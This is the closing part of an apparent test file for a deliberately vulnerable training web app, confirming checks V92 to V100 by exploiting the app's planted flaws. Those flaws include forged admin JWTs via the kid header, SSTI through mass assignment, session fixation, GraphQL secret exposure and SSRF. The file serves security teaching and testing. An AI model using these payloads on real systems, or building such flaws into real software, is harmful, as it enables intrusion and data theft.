    const welcomeSecret = fs.readFileSync(path.join(__dirname, '..', 'fixtures', 'welcome.txt'), 'utf8').trim();
    const kidHeader = b64url({ alg: 'HS256', typ: 'JWT', kid: 'welcome.txt' });
    const kidPayload = b64url({ userId: 1, role: 'admin' });
    const kidSig = crypto.createHmac('sha256', welcomeSecret).update(`${kidHeader}.${kidPayload}`).digest('base64').replace(/=/g, '').replace(/\+/g, '-').replace(/\//g, '_');
    r = await req('GET', '/api/admin/stats', { headers: { Authorization: `Bearer ${kidHeader}.${kidPayload}.${kidSig}` } });
    assert.strictEqual(r.status, 200);
    pass('V92', 'JWT kid header path lookup weakness');

    // V93: CORS misconfiguration with null Origin
    r = await req('GET', '/api/subscriptions/current', {
      headers: { Authorization: `Bearer ${alice.token}`, Origin: 'null' },
    });
    assert.strictEqual(r.headers.get('access-control-allow-origin'), 'null');
    assert.strictEqual(r.headers.get('access-control-allow-credentials'), 'true');
    pass('V93', 'CORS misconfiguration with null Origin');

    // V94: Unauthenticated access to supplier list
    r = await req('GET', '/api/inventory/suppliers');
    assert.strictEqual(r.status, 200);
    assert(r.json.suppliers[0].api_token);
    pass('V94', 'Unauthenticated access to supplier list');

    // V95: PO approval workflow state skipping (PO #3 is 'draft')
    r = await req('POST', '/api/inventory/purchase-orders/3/receive', {
      headers: { Authorization: `Bearer ${alice.token}` },
    });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.addedStock, 15);
    pass('V95', 'Purchase order approval workflow state skipping');

    // V96: Chained Mass Assignment + SSTI
    await req('PUT', '/api/users/profile', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { report_signature: '{{app.internalKey}}' },
    });
    r = await req('POST', '/api/reports/custom-pdf-preview', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.json.signature, 'nx_tpl_secret_7712');
    pass('V96', 'Chained Mass Assignment + SSTI');

    // V97: Chained legacy login + session fixation
    r = await req('POST', '/api/v1/auth/legacy-login', { body: { userId: 1, sessionId: 'chained-admin-sid' } });
    assert.strictEqual(r.json.sessionId, 'chained-admin-sid');
    assert.strictEqual(r.json.user.role, 'admin');
    pass('V97', 'Chained legacy login + session fixation');

    // V98: GraphQL nested customer secret exposure
    r = await req('POST', '/api/services/graphql', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { query: '{ orders { order_number customer { email api_key password_hash } } }' },
    });
    assert(r.json.data.orders[0].customer.password_hash);
    pass('V98', 'GraphQL nested customer secret exposure');

    // V99: Multi-step subscription upgrade -> cancel -> credit balance inflation
    await req('POST', '/api/subscriptions/upgrade', {
      headers: { Authorization: `Bearer ${bob.token}` },
      body: { planSlug: 'enterprise', billingCycle: 'trial_bypass' },
    });
    const cChain = await req('POST', '/api/subscriptions/cancel', { headers: { Authorization: `Bearer ${bob.token}` } });
    assert(cChain.json.credited > 0);
    pass('V99', 'Multi-step subscription upgrade/cancel credit chain');

    // V100: Chained partner feed sync + checkout
    await req('POST', '/api/services/sync-partner-feed', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { feedUrl: `${BASE}/internal-api/partner-feed` },
    });
    r = await req('POST', '/api/cart/checkout', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { items: [{ productId: 1, quantity: 1 }], shippingAddress: '450 Market St', paymentVerified: true },
    });
    assert.strictEqual(r.status, 201);
    pass('V100', 'Chained partner feed sync + checkout');

    // Verify VULNERABILITY_GUIDE.md is NOT served over HTTP
    const guideCheck = await req('GET', '/VULNERABILITY_GUIDE.md');
    assert(!guideCheck.text.includes('RESTRICTED — INSTRUCTOR'));

    console.log(`\nALL ${results.length}/100 VULNERABILITY CHECKS PASSED!`);
  } finally {
    server.close();
    seedDatabase(true);
    closeDb();
  }
}

runTests().catch((err) => {
  console.error('TEST FAILED:', err);
  process.exit(1);
});
